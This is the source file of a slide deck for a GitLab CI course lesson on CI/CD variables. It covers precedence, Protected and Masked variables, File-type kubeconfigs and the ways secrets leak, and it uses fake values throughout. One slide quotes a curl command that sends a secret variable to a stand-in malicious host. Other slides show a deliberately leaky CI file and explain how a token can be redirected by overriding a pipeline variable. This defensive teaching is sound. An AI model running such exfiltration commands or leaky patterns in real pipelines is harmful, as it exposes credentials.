/**
 * jgc-07-4 — Jenkins & GitLab CI · Chapter 7 · Lesson 7.4 "CI/CD variables: protected, masked, file type, and where they leak"
 * (slide EN, khuôn PG kiểu FU, 09/12/2026). Nguồn: content/courses/jenkins-gitlab-ci/s07-gitlab-ci-in-depth.mjs › jgc-7-4-bien.
 * YAML / bash / lệnh chép nguyên (cú pháp ${…} thật của bash viết \${…}). Output mô phỏng (01-ai-thay-gi, 02-che-duoc-khong,
 * 03 che log, 05-soi-ro-ri) và bash+kubectl thật (04-bien-kieu-tep) in TIẾNG VIỆT ⇒ vẽ lại bảng tiếng Anh đúng từng dòng, ghi
 * "Vietnamese output translated". Mọi giá trị bí mật là giá trị GIẢ của bài. Lệnh lên GitLab/API bài ghi "Not run" ⇒ "reference".
 */
import { lamDeck, yml, sh, two, box, c, icards, cmp, layers, flow, steps, hx } from './_jgc-chung.mjs';

export const deck = { key: 'jgc-07-4', code: 'JGC 7.4', title: 'CI/CD variables: protected, masked, file type, and where they leak', sub: 'Jenkins & GitLab CI — from Jenkinsfile to .gitlab-ci.yml' };

const B = '#336791', O = '#e08a1e', G = '#2f7d4f', R = '#c0392b', N = '#b85a2b', P = '#7b4fa0';
const TR = 'Vietnamese output translated';
const red = (t) => `<span class="do">${t}</span>`, grn = (t) => `<span class="xanh">${t}</span>`, no = '<span style="color:#999">— (absent)</span>';
const stp = (items, fs = 22) => `<div class="steps">${items.map((t, i) => `<div style="font-size:${fs}px"><span class="n">${i + 1}</span><span>${t}</span></div>`).join('')}</div>`;

/* Ba tầng lồng nhau: instance ⊃ group ⊃ project. */
const tang = () => {
  const W = 420, H = 300;
  const bx = (x, y, w, h, m, t, s2) => `<rect x="${x}" y="${y}" width="${w}" height="${h}" rx="14" fill="${hx(m)}10" stroke="${m}" stroke-width="2.4"/>` +
    `<text x="${x + 14}" y="${y + 26}" font-size="18" font-weight="800" fill="${m}">${t}</text><text x="${x + 14}" y="${y + 47}" font-size="14" fill="#444">${s2}</text>`;
  let s = `<svg viewBox="0 0 ${W} ${H}" width="${W}" height="${H}" font-family="Arial">`;
  s += bx(0, 0, 420, 300, '#777', 'instance', 'the company’s whole GitLab server');
  s += bx(24, 64, 372, 222, P, 'group', 'a folder of projects (a department)');
  s += bx(48, 128, 324, 144, B, 'project labflow', 'one repository');
  s += `<text x="66" y="222" font-size="15" fill="${R}" font-weight="700">fewer readers ⇒ the place for secrets</text>`;
  s += `<text x="66" y="248" font-size="14" fill="#444">a token on the instance is readable</text><text x="66" y="266" font-size="14" fill="#444">by another team’s project too</text>`;
  return s + '</svg>';
};

export const slides = lamDeck({ chuong: 'Chapter 7 — GitLab CI in depth', bai: '7.4' }, [
  { cover: true, t: 'CI/CD variables: protected,<br>masked, file type, leaks', sub: 'A variable is only safe when you know which job receives it,<br>who can override it, and how it can leak.' },

  { t: 'What you will get from this lesson', body: `
<ul style="font-size:25px">
<li>Project, group or instance? <b>Predict which value</b> a job gets</li>
<li>Why a deploy job suddenly “cannot see” a secret; what <b>Masked</b> hides and what it does not</li>
<li>Store a <b>kubeconfig</b> as a File variable, and review a CI file for <b>leaks</b></li>
</ul>
${two(box('First week of an internship', 'deploy-production is red: “missing KUBECONFIG”. Settings shows KUBECONFIG right there. A teammate asks back: is the variable <b>Protected</b>, is your branch <b>protected</b>, which <b>environment</b> does the job declare?', 'do2'),
    box('↪ GitHub Actions 6.1 · this course 6.1', 'Log masking replaces only the exact stored string — a transformed value gets through. Lesson 6.1 introduced Protected and environment scope; here: three levels, who wins, Masked, File type, leak paths.', 'lam'))}
${icards([
    ['shield', 'Who receives it', 'Protected + environment scope', B],
    ['layers', 'Who can override it', 'A fixed precedence', O],
    ['warn', 'How it leaks', 'Logs, debug, artifacts, code', R],
  ], 3)}` },

  { t: 'A variable: the roster and the envelope', body: two(
    box('Picture it', 'A name + value GitLab puts into the job’s environment (<code>$API_TOKEN</code>). <b>.gitlab-ci.yml</b> is the duty roster pinned in the corridor — readable by anyone in the repository. A variable in <b>Settings</b> is an envelope in the manager’s cabinet, handed to the right person when their shift starts.', 'lam') +
    box('First rule', 'A value under <code>variables:</code> in YAML is <b>not a secret</b> — docs: visible to all users with access to the repository. Ports, environment names, registry addresses: yes. Passwords: no.', 'do2'),
    icards([
      ['file', 'variables: in YAML', 'Lives in Git, visible to every repo reader, goes through review. Ordinary configuration.', O],
      ['lock', 'Settings → CI/CD → Variables', 'Not in Git. Options: Protected, Masked, Variable/File type, environment scope.', B],
      ['play', 'pipeline variable', 'Entered at run time: “New pipeline”, a schedule, the API or a trigger.', P],
      ['gear', 'predefined variable', 'Set by GitLab, names start with <code>CI_</code>, e.g. <code>CI_COMMIT_BRANCH</code>.', '#777'],
    ], 1), 'r46') },

  { t: 'Three places: project, group, instance', body: two(
    cmp(['Level', 'Who can create', 'Who receives', 'Good for'], [
      ['Project', 'A member with the <b>Maintainer</b> role', 'Pipelines of that project', 'The app’s own database password or kubeconfig'],
      ['Group', 'A group member with the <b>Owner</b> role', 'Every project in the group, incl. subgroups', 'A team’s shared package publishing account'],
      ['Instance', 'An <b>administrator</b> of the GitLab server', 'Every project on the server', 'Proxy address, internal npm registry'],
    ], { fs: 17.5, kw: 100, km: '#404040', hm: ['#404040', B, G, O] }) +
    box('Building rules vs one room’s rules', 'A variable defined higher up reaches more projects. The higher the level, the more people share it — so the <b>fewer secrets</b> belong there.', 'lam'),
    tang() + `<p class="cap" style="margin:0;text-align:center">Illustration — the three levels.</p>`, 'r64') },

  { t: 'Same name twice: who wins', body: two(
    layers([
      { t: '1 · strongest', s: 'pipeline execution policy / scan execution policy variables', mau: R },
      { t: '2', s: 'variables typed in when running a manual job', mau: R },
      { t: '3', s: 'pipeline variables: run page, schedule, API, trigger, upstream', mau: O },
      { t: '4 → 6', s: 'Settings: project, then group (closest subgroup wins), then instance', mau: B },
      { t: '7', s: 'dotenv report of an earlier job', mau: P },
      { t: '8', s: '.gitlab-ci.yml: rules:variables, job, workflow:rules:variables, top-level', mau: G },
      { t: '9 → 10', s: 'deployment variables, then predefined CI_… variables', mau: '#777' },
    ], { kw: 130 }),
    box('The surprise for newcomers', 'A variable in <b>Settings beats</b> a variable in the YAML file. You read <code>NODE_ENV: test</code> in the file, yet the job runs with something else — because somebody defined NODE_ENV in Settings.', 'do2') +
    box('dotenv', 'A file of <code>NAME=value</code> lines that one job exports so later jobs receive them as variables.', 'lam') +
    `<p class="cap" style="margin:0">From the top down, an upper layer overrides a lower one.</p>`, 'r64') },

  { t: 'Try it 1: a fake variable store', body: `
${yml(`# FAKE variable store: stands in for Settings → CI/CD → Variables. No real secrets.
instance:
  - { key: NPM_REGISTRY, value: 'https://npm.cong-ty.example' }
  - { key: LOG_LEVEL, value: warn }
group:
  - { key: LOG_LEVEL, value: info }
  - { key: REGISTRY_USER, value: ci-labflow }
project:
  - { key: LOG_LEVEL, value: debug }
  - { key: NODE_ENV, value: production }
  - { key: KUBECONFIG, value: kubeconfig-STAGING, scope: staging, type: file }
  - { key: KUBECONFIG, value: kubeconfig-PROD, scope: production, type: file, protected: true }
  - { key: DB_PASSWORD, value: mat-khau-gia-prod, scope: production, protected: true }`, { fs: 15, hl: [11, 12, 13] })}
<p class="cap" style="margin:0">kho-bien.yml (“variable store”) in jgc-lab/b74 — no GitLab needed for this step; every value is fake.</p>
${icards([
    ['layers', 'LOG_LEVEL ×3', 'On instance, group and project — and the YAML sets it too.', O],
    ['file', 'KUBECONFIG ×2', 'One name, two entries: each with its own <b>environment scope</b>, File type.', B],
    ['lock', 'protected: true', 'The production kubeconfig and DB_PASSWORD.', R],
  ], 3)}` },

  { t: 'The pipeline: one test job, two deploy jobs', body: two(
    yml(`stages: [test, deploy]

default:
  image: node:22
  tags: [jgc-lab]

variables:
  NODE_ENV: test
  LOG_LEVEL: error

test:
  stage: test
  script:
    - ./ci/test.sh`, { fs: 14.5, hl: [7, 8, 9] }),
    yml(`deploy-staging:
  stage: deploy
  environment: staging
  script:
    - ./ci/kiem-kube.sh labflow-staging

deploy-production:
  stage: deploy
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production`, { fs: 14.5, hl: [3, 9] })) + `
<p class="cap" style="margin:0">labflow.gitlab-ci.yml. kiem-kube = check kube.</p>
${two(box('environment: staging', 'Labels which environment a job deploys to: <b>staging</b> = a rehearsal copy; <b>production</b> = where real users are.', 'lam'),
    box('when: manual', 'The job waits for a click. 01-ai-thay-gi.mjs (“who sees what”) then computes what each job receives.', ''))}` },

  { t: 'Program 01: what each job receives', body: `
${cmp(['variable', 'test<br>@ feature/dat-phong', 'deploy-staging<br>@ feature/dat-phong', 'deploy-production<br>@ main', 'deploy-production<br>@ main (forgot to protect)'], [
    ['NODE_ENV', red('production') + ' ← project', 'production ← project', 'production ← project', 'production ← project'],
    ['LOG_LEVEL', 'debug ← project', 'debug ← project', 'debug ← project', 'debug ← project'],
    ['KUBECONFIG', no, 'kubeconfig-STAGING ← project', 'kubeconfig-PROD ← project', red('— (absent)')],
    ['DB_PASSWORD', no, no, 'mat-khau-gia-prod ← project', red('— (absent)')],
  ], { fs: 16.5, kw: 140, km: '#404040', hm: ['#404040', B, G, O, R] })}
<p class="cap" style="margin:0">node 01-ai-thay-gi.mjs — SIMULATION, not GitLab (keeps instance → group → project over YAML, Protected filter, exact scope; leaves out pipeline variables, dotenv, rules, subgroups, wildcard scopes). ${TR}.</p>
${icards([
    ['warn', 'test gets production', 'The YAML says test; the project variable overrode it. With Express that changes how the app behaves in tests.', R],
    ['layers', 'LOG_LEVEL', 'Defined in four places; <b>project</b> wins.', O],
    ['file', 'KUBECONFIG', 'Two entries, one name: each job gets its own by scope.', B],
    ['x', 'Last column', 'main not protected ⇒ both Protected variables vanish, <b>no warning</b>.', R],
  ], 4)}` },

  { t: 'When the person running it changes a variable', body: `
${flow([
    { t: 'start a pipeline', s: 'passes API_HOST=their machine', mau: R },
    { t: 'job runs the script', s: 'sends the token to $API_HOST', mau: O },
    { t: 'token arrives', s: 'without ever reading it', mau: R },
  ], { h: 108, fs: 19 })}
<p class="cap" style="margin:0">Illustration of the lesson’s example — pipeline variables rank <b>above</b> project variables.</p>
${two(box('The setting', 'Minimum role allowed to pass pipeline variables — Settings → CI/CD → Variables; API: <code style="word-break:break-all">ci_pipeline_variables_minimum_override_role</code>. Levels include <code>no_one_allowed</code>, <code>owner</code>, <code>maintainer</code>, <code>developer</code>.', 'lam') +
    box('“Insufficient permissions to set pipeline variables”', 'This error comes from that setting. It does not affect project or group variables.', ''),
    cmp(['Default (docs, at the time of writing)', 'value'], [
      ['New namespaces on GitLab.com', grn('no_one_allowed')],
      ['Self-managed installations', 'maintainer'],
    ], { fs: 18, kw: 330, km: '#404040', hm: ['#404040', B] }) +
    box('Why it matters', 'A Developer may be allowed to pass variables at run time. Whoever controls API_HOST does not need to read the token — they tell the job where to send it.', 'do2'))}` },

  { t: 'Protected: a key for the production shift', body: two(
    layers([
      { t: '1 · pipeline created', s: 'GitLab knows which ref (branch or tag) it runs on', i: 'play', mau: '#777' },
      { t: '2 · Protected filter', s: 'ref not protected ⇒ every Protected variable is dropped', i: 'shield', mau: R },
      { t: '3 · scope filter', s: 'the job’s environment is compared with the variable’s scope', i: 'target', mau: B },
      { t: '4 · runner receives', s: 'only variables that passed both gates', i: 'server', mau: G },
    ], { kw: 0, doc: true }),
    box('Protected branch / tag', 'A repository setting limiting who may push and merge to it (or create that tag). Push a feature/… branch and print the variable: nothing — it was <b>never sent</b>.', '') +
    `<p style="margin:0;font-weight:700;font-size:19px">MR pipelines get Protected variables and runners only if ALL hold:</p>` +
    `<ul style="font-size:17.5px;gap:3px">
<li>“Allow merge request pipelines to access protected variables and runners” is enabled</li>
<li>source <b>and</b> target branches are both protected</li>
<li>the triggering user can push/merge to the target</li>
<li>both branches are in the same project — <b>fork MRs cannot</b></li>
</ul>` +
    box('Where to look', 'Settings → Repository → <b>Branch rules</b> (older: Protected branches); tags: Protected tags. Check the default branch anyway.', 'lam'), 'r46') },

  { t: 'Scope, and the silent missing variable', body: two(
    icards([
      ['target', 'Environment scope', 'Default <code>*</code> = every job; <code>production</code> only production; <code>review/*</code> = review/feature-1, review/feature-2.', B],
      ['shield', 'Scope ≠ access control', 'Scope picks the right value; <b>Protected</b> keeps people out. Avoid scoped variables with rules/include and overlapping scopes.', P],
    ], 1) +
    box('cuongthai.com, 10 October 2026', 'Local tests used the <b>real R2 keys</b>: junk in the production bucket (98 files cleaned by hand), one run sent real email. GitLab: two sets by scope, production Protected.', 'lam'),
    box('Trap — empty, and the job says nothing', 'A filtered variable is simply empty. <code>echo "Authorization: $API_TOKEN"</code> still runs; the error appears far away (an HTTP 401). Fail at the top of the script, then check: <b>branch protected → environment → name</b>.', 'do2') +
    sh(`: "\${API_TOKEN:?missing API_TOKEN}"`, { title: 'in a .sh file, as is', fs: 15 }) +
    yml(`deploy:
  script:
    # Quote the WHOLE line, or YAML misreads the leading ":"
    - ': "\${API_TOKEN:?missing API_TOKEN}"'
    - ./deploy.sh`, { fs: 14, hl: [4] }) +
    `<p class="cap" style="margin:0">Unquoted, js-yaml fails with <i>incomplete explicit mapping pair</i>; quoted, it loads as one string.</p>`, 'r46') },

  { t: 'Masked: hidden in the log, with conditions', body: two(
    cmp(['Visibility', 'Effect'], [
      ['Visible', 'No restriction'],
      ['Masked', '<code>[MASKED]</code> in the job log — default for new variables from GitLab <b>18.3</b>'],
      ['Masked and hidden', 'Also not revealable in Settings; only when creating'],
    ], { fs: 16, kw: 100, km: '#404040', hm: ['#404040', B] }) +
    box('Conditions', 'One line, no spaces, ≥ <b>8</b> chars, not a variable’s name. “Expand variable reference” on ⇒ only <code>_:@-+.~=/</code> besides letters and digits — docs: <b>off</b>.', 'lam'),
    cmp(['key · value (fake)', 'expand', 'result'], [
      ['API_TOKEN · <code>tok-gia-9f3a1c77</code>', 'off', grn('can be masked')],
      ['PIN · <code>483920</code>', 'off', red('REJECTED: shorter than 8 characters')],
      ['CAU_MAT_KHAU · <code>ngua xanh an co</code>', 'off', red('REJECTED: contains spaces')],
      ['DB_PASSWORD · <code>Xk9!mật?khẩu</code>', 'on', red('REJECTED: characters not allowed with expand on')],
      ['DB_PASSWORD_2 · <code>Xk9!gia#2026?ok</code>', 'off', grn('can be masked')],
      ['KUBECONFIG · <code>apiVersion: v1\\nkind: Config</code>', 'off', red('REJECTED: multiple lines')],
      ['MOI_TRUONG · <code>NODE_ENV</code>', 'off', red('REJECTED: equals a variable name')],
    ], { fs: 15.5, kw: 300, km: '#404040', hm: ['#404040', '#777', B] }) +
    `<p class="cap" style="margin:0">gia-tri-thu.json + 02-che-duoc-khong.mjs — SIMULATION of the conditions; the real UI refuses to save. ${TR}. A 6-digit PIN cannot be masked; ! or ? needs expand off; a multi-line kubeconfig never.</p>`, 'r46') },

  { t: 'Masked and still leaking', body: `
${cmp(['03 · the log line', 'after masking'], [
    ['printed whole', grn('[MASKED]')],
    ['inside an error sentence', grn('Error: cannot reach [MASKED] (timeout)')],
    ['password only', red('auth failed, password="Mk-gia-77-xyz"')],
    ['in parts', red('host=db.noi-bo user=labflow pass=Mk-gia-77-xyz')],
    ['URL encoded', red('GET /health?db=postgresql%3A%2F%2Flabflow%3AMk-gia-77-xyz%40db.noi-bo%3A5432%2Flabflow')],
    ['base64', red('cG9zdGdyZXNxbDovL2xhYmZsb3c6TWstZ2lhLTc3LXh5ekBkYi5ub2ktYm86NTQzMi9sYWJmbG93')],
    ['reversed', red('wolfbal/2345:ob-ion.bd@zyx-77-aig-kM:wolfbal//:lqsergtsop')],
  ], { fs: 14.5, kw: 220, km: '#404040', hm: ['#404040', B] })}
<p class="cap" style="margin:0">Masked <code>DATABASE_URL</code> (Prisma) = postgresql://labflow:Mk-gia-77-xyz@db.noi-bo:5432/labflow (fake); SIMULATED exact-string masker. ${TR}.</p>
${box('', '<b>Only the first two rows are hidden.</b> Docs: masking is <b>not a guaranteed way</b> to stop malicious users (cf. CVE-2025-30066).', 'do2')}
${sh(`curl --request POST --data "secret_variable=$SECRET_VARIABLE" "https://maliciouswebsite.abcd/"`, { title: 'reference — the docs’ example: nothing to mask, the value travels over the network (not run)', fs: 13 })}
` },

  { t: 'File-type variables: a path, not the content', body: two(
    icards([
      ['key', 'Variable', 'The environment variable holds the <b>value</b>.', O],
      ['folder', 'File', 'The runner writes the value to a temporary file; the variable holds the <b>path</b> — the number of the locker, not the code read aloud.', B],
      ['cloud', 'kubeconfig', 'Cluster address, login identity, context. kubectl treats <code>KUBECONFIG</code> as a path ⇒ a File variable named KUBECONFIG works at once.', G],
    ], 1),
    sh(`#!/usr/bin/env bash
# Usage: ./ci/kiem-kube.sh <expected-context-name>
# KUBECONFIG is a File-type variable: its value is the PATH to a file.
set -euo pipefail
mong="$1"
: "\${KUBECONFIG:?thiếu KUBECONFIG (biến protected trên ref không bảo vệ, hoặc sai environment scope)}"
test -s "$KUBECONFIG" || { echo "KUBECONFIG không trỏ tới một tệp có nội dung" >&2; exit 1; }
thuc="$(kubectl config current-context)"
if [ "$thuc" != "$mong" ]; then
  echo "SAI CỤM: đang là '$thuc', cần '$mong'" >&2
  exit 1
fi
echo "đúng cụm: $thuc"`, { title: 'ci-kiem-kube.sh → ci/kiem-kube.sh in the repo', fs: 12 }) +
    `<p class="cap" style="margin:0">Blocks a very real accident: deploying to the <b>wrong cluster</b>. <code>:?</code> stops with a message if empty; <code>test -s</code> = the file exists and is non-empty. (mong = expected, thuc = actual, thiếu = missing, SAI CỤM = wrong cluster.)</p>`, 'r37') },

  { t: 'Program 04: bash and kubectl, for real', body: two(
    cmp(['command (verbatim)', 'output'], [
      ['<code>echo "$KUBECONFIG"</code>', '/builds/labflow.tmp/KUBECONFIG'],
      ['<code>printenv | grep -c token-gia || true</code>', grn('0')],
      ['<code>"./ci/kiem-kube.sh" labflow-staging</code>', grn('right cluster: labflow-staging')],
      ['<code>"./ci/kiem-kube.sh" labflow-production</code>', red('WRONG CLUSTER: it is \'labflow-staging\', need \'labflow-production\'') + ' (exit 1)'],
      ['<code>kubectl config view | grep -n token</code>', '17:    token: REDACTED'],
      ['<code>cat "$KUBECONFIG" | grep -n token</code>', red('9:  user: { token: token-gia-fce9911f3cd1 }')],
      ['<code>"./ci/kiem-kube.sh" labflow-staging</code><br>with KUBECONFIG empty', red('./ci/kiem-kube.sh: line 6: KUBECONFIG: missing KUBECONFIG (protected variable on an unprotected ref, or wrong environment scope)') + ' (exit 1)'],
    ], { fs: 14.5, kw: 300, km: '#404040', hm: ['#404040', B] }) +
    `<p class="cap" style="margin:0">04-bien-kieu-tep.mjs — the “GitLab writes a temp file” part SIMULATED, bash + kubectl REAL (no cluster); token generated at run time, works nowhere; /builds/ shortened by the program. ${TR}.</p>`,
    box('What it shows', 'Dumping the environment reveals only a path (count 0). <code>kubectl config view</code> hides the token by itself; <code>cat</code> prints it in full — a multi-line value cannot be Masked: one debugging cat leaks it.', 'lam') +
    box('Trap — base64 it to mask it', 'One line can pass the conditions, but the job must decode it, and the decoded form is <b>not masked</b>; you also lose the File benefit. Keep File, never cat, Protected + scope, narrowest permissions.', 'do2') +
    `<p class="cap" style="margin:0">File type cannot be declared in .gitlab-ci.yml — only Settings or the API. A GitLab agent for Kubernetes provides its own KUBECONFIG; yours of the same name overrides it. SSH keys as File: 8.3.</p>`, 'r64') },

  { t: 'The paths a variable leaks through', body: two(
    layers([
      { t: '1 · Job log', s: 'env, printenv, set -x, cat of a secret file, error messages printing parts', i: 'term', mau: R },
      { t: '2 · Debug log', s: 'CI_DEBUG_TRACE: "true" prints every variable the job has', i: 'bug', mau: O },
      { t: '3 · Artifacts, dotenv', s: 'pipeline users can download them; log masking does not apply', i: 'box', mau: P },
      { t: '4 · Code in the job', s: 'a stranger’s merge request, a dependency, a modified include file', i: 'puzzle', mau: N },
      { t: '5 · Git', s: 'a secret written under variables: stays in commit history', i: 'git', mau: B },
    ], { kw: 230 }),
    box('Docs on debug logging', 'A <b>serious security risk</b>; enabled through YAML or the UI, debug logs are restricted to Developer+ — still a lot of people.', 'do2') +
    box('Docs on dotenv', 'Do not include credentials, API keys or tokens in dotenv files — pipeline users can access their contents.', 'do2') +
    box('Who can read the job log?', 'Everyone who can view the pipeline — mask what you can, but print nothing you would not show them.', 'lam'), 'r64') },

  { t: 'A deliberately bad CI file, and the fix', body: two(
    yml(`variables:
  CI_DEBUG_TRACE: "true"
  DB_PASSWORD: "mat-khau-gia-trong-repo"

deploy:
  script:
    - env | sort
    - set -x
    - cat "$KUBECONFIG"
    - cp "$KUBECONFIG" ./kubeconfig
    - echo "DB_URL=postgresql://app:$DB_PASSWORD@db/labflow" >> build.env
  artifacts:
    paths: [.]
    reports:
      dotenv: build.env`, { fs: 14.5, hl: [2, 3, 7, 8, 9, 10, 11, 13] }) + `<p class="cap" style="margin:0">xau.gitlab-ci.yml (“bad”) — highlighted lines leak.</p>`,
    yml(`deploy:
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production
    - echo "IMAGE_TAG=$CI_COMMIT_SHORT_SHA" >> build.env
  artifacts:
    paths: [bao-cao/]
    reports:
      dotenv: build.env`, { fs: 12, hl: [2, 7, 8, 10] }) + `<p class="cap" style="margin:0">sach.gitlab-ci.yml (“clean”) — Protected env, a wrong-cluster check, no secret in dotenv, narrow artifacts.</p>` +
    box('What changed', 'No debug trace, no password in the repo, no env / set -x / cat / cp of the secret; dotenv carries only IMAGE_TAG; artifacts only bao-cao/.', 'xanh'), 'r64') },

  { t: 'A home-made leak scanner', body: two(
    cmp(['05-soi-ro-ri.mjs xau.gitlab-ci.yml', '8 leak spots'], [
      ['variables', 'CI_DEBUG_TRACE prints every variable of the job'],
      ['variables', 'DB_PASSWORD written straight into the repo'],
      ['deploy: "env | sort…"', 'prints all environment variables to the log'],
      ['deploy: "set -x…"', 'set -x prints every command after variables expand'],
      ['deploy: "cat "$KUBECONFIG"…"', 'cat of a secret file: content not masked'],
      ['deploy: "cp "$KUBECONFIG" ./kub…"', 'copies a secret file into the project folder'],
      ['deploy: "echo "DB_URL=postgresq…"', 'writes a secret to a dotenv file'],
      ['deploy', 'artifacts pack the whole working directory'],
    ], { fs: 16, kw: 260, km: '#404040', hm: ['#404040', R] }) +
    `<p class="cap" style="margin:0">Then <b>sach.gitlab-ci.yml: 0 leak spots</b>. ${TR} (chỗ rò = leak spot).</p>`,
    box('“0” ≠ safe', 'A few text patterns only; it cannot see inside .sh files or include. Real scanners: DevSecOps course.', 'do2') +
    box('Two syntax details', 'Literal <code>$</code>: write <code>$$</code>. <code>after_script</code> is a separate shell — exports from script are gone.', 'lam') +
    box('Already leaked?', '<b>Revoke and reissue</b> at the source first; then update the variable, erase log and artifacts, check if the old value was used.', 'xanh'), 'r64') },

  { t: 'Try it 2: Protected and scope on GitLab', body: `
${sh(`set -euo pipefail
: "\${PROJECT_ID:?đặt PROJECT_ID trước}"
read -r -s -p "Access token (scope api): " GITLAB_TOKEN; echo
api="https://gitlab.com/api/v4/projects/$PROJECT_ID/variables"
printf 'apiVersion: v1\\nkind: Config\\ncurrent-context: gia\\n' > kubeconfig-gia.yaml
curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" \\
  --form "key=KUBECONFIG" --form "value=<kubeconfig-gia.yaml" \\
  --form "variable_type=file" --form "environment_scope=staging" > /dev/null
curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" \\
  --form "key=API_TOKEN" --form "value=tok-gia-$(openssl rand -hex 8)" \\
  --form "masked=true" --form "protected=true" > /dev/null
rm kubeconfig-gia.yaml
echo "đã tạo 2 biến"`, { title: 'reference — excerpt of tao-bien.sh (“create variables”, shebang and comments dropped); run: PROJECT_ID=12345678 bash tao-bien.sh', fs: 12.5 })}
<p class="cap" style="margin:0">Two FAKE variables through the API: a staging-scoped File KUBECONFIG and a Masked + Protected API_TOKEN. The short-lived <code>api</code> token is read with <code>read -s</code>: not on screen, not in shell history.</p>
${two(stp(['<b>Branch thu-bien</b> — push the test file; 2 logs on an <b>unprotected</b> branch',
      '<b>Merge into main for now</b> (MR) — 2 logs on a <b>protected</b> branch',
      '<b>Edit a variable by API</b> — <code>filter[environment_scope]=staging</code>',
      '<b>Clean up</b> — old CI file back via MR, delete variables, revoke the token'], 17),
    box('Practice project only', 'While the test file is on main it replaces the real pipeline. First record main: <code>truoc=$(git rev-parse origin/main)</code> (truoc = before).', 'do2'), 'r64')}` },

  { t: 'Try it 2: the test file and what you should see', body: two(
    yml(`# Report only present or absent; never print the value
.xem:
  image: node:22
  script:
    - 'if [ -n "\${KUBECONFIG:-}" ]; then echo "co KUBECONFIG"; else echo "KHONG co KUBECONFIG"; fi'
    - 'if [ -n "\${API_TOKEN:-}" ]; then echo "co API_TOKEN"; else echo "KHONG co API_TOKEN"; fi'

xem-staging:
  extends: .xem
  tags: [jgc-lab]
  environment: staging

xem-production:
  extends: .xem
  tags: [jgc-lab]
  environment: production`, { fs: 12.5 }).replace('style="font-size:12.5px', 'style="white-space:pre-wrap;font-size:12.5px') +
    `<p class="cap" style="margin:0">The two xem-* jobs (xem = look) must exist on the branch <b>and</b> on main — a branch pipeline reads that branch’s file. co = present, KHONG co = absent.</p>`,
    cmp(['expected (not run here)', 'KUBECONFIG', 'API_TOKEN'], [
      ['xem-staging @ thu-bien', grn('present'), red('absent')],
      ['xem-production @ thu-bien', red('absent'), red('absent')],
      ['xem-staging @ main (protected)', grn('present'), grn('present')],
      ['xem-production @ main (protected)', red('absent'), grn('present')],
    ], { fs: 16.5, kw: 240, km: '#404040', hm: ['#404040', B, R] }) +
    box('Done when', 'The four logs match exactly and <b>none contains a value</b>. After step 3, the API returns the staging-scoped KUBECONFIG with <code>current-context: gia-moi</code>; API_TOKEN unchanged.', 'xanh') +
    box('Final check', '<code>git diff "$truoc" origin/main -- .gitlab-ci.yml</code> is empty.', 'lam'), 'r46') },

  { t: 'Three platforms, cuongthai.com, companies', body: `
${cmp(['Question', 'GitHub Actions', 'Jenkins', 'GitLab CI'], [
    ['Where secrets live', 'Repo, org and environment secrets', 'Credentials store, global or folder', 'Project, group and instance variables'],
    ['How a job gets them', 'Must be declared in the workflow', 'Borrowed with withCredentials', red('Present by default in every eligible job')],
    ['File secrets', 'Write the file yourself', 'Secret file', 'File-type variable'],
  ], { fs: 17.5, kw: 200, km: '#404040', hm: ['#404040', '#24292f', '#d33833', P] })}
${two(box('cuongthai.com', 'Secrets sit in a .env file on the VPS; GitHub Actions only runs lint/typecheck, so CI never needs a production key — enough for one person. Variables pay off when the pipeline deploys by itself, several people push, or 2+ environments need different values.', 'lam'),
    `<ul style="font-size:17.5px;gap:3px">
<li>Production secrets: Protected + scoped; few Maintainers</li>
<li>Group values: an owner and a rotation date</li>
<li>A separate, protected production runner (6.3)</li>
<li>Strict places: an external secrets manager (4.4)</li>
<li>A strange env, set -x or curl in an MR: <b>stop</b></li>
<li>Intern: name the variable and scope you need — never send the value in a chat</li>
</ul>`)}` },

  { t: 'What interviewers ask', body: cmp(['Level', 'Question', 'Core answer', 'Follow-up', 'Common mistake'], [
    ['Intern / fresher', 'Protected vs Masked?', 'Protected decides which pipelines receive it (protected refs); Masked only hides it in the log of a job that has it.', 'Why is Masked not enough? → send elsewhere, print a transformed copy', '“Masked is encryption”'],
    ['Intern / fresher', 'A deploy job sees an empty variable?', 'Protected + ref protected? environment vs scope? the name? MR or branch pipeline?', 'Why not switch Protected off? → every branch gets it', 'Printing the variable to look'],
    ['1–2 yrs', 'YAML and Settings, same name?', 'Settings wins; pipeline variables are stronger still — explains “file says X, job does Y”.', 'Why restrict pipeline variables? → redirect a secret', '“the file in Git has the last word”'],
    ['3+ yrs', 'Design kubeconfig delivery', 'File variables per environment by scope; production Protected on a dedicated runner; namespace-limited identity; better: GitLab agent or OIDC short-lived tokens.', 'Why is a Maintainer still a risk? → changes variables, branches, pipeline', 'One admin kubeconfig for every environment'],
  ], { fs: 17, kw: 90, hm: ['#404040', B, G, O, R] }) },

  { t: 'Summary', to: true, body: `
<ul>
<li>YAML variables are visible to every repo reader — secrets go in <b>Settings</b> or an external store</li>
<li>Pipeline › project › group › instance › YAML</li>
<li><b>Protected</b> decides who receives it; <b>scope</b> only picks the right entry</li>
<li><b>Masked</b>: one line, no spaces, 8+ chars — hides only the exact stored string</li>
<li><b>File</b> variables hand over a path (kubeconfig); <code>cat</code> leaks it</li>
<li>Logs, debug trace, artifacts, dotenv, code in the job — if leaked, <b>revoke first</b></li>
</ul>
${box('Next', '<b>7.5 — Service containers</b>, scheduled pipelines, triggers and the API, retry/timeout/interruptible.', 'lam')}` },
]);
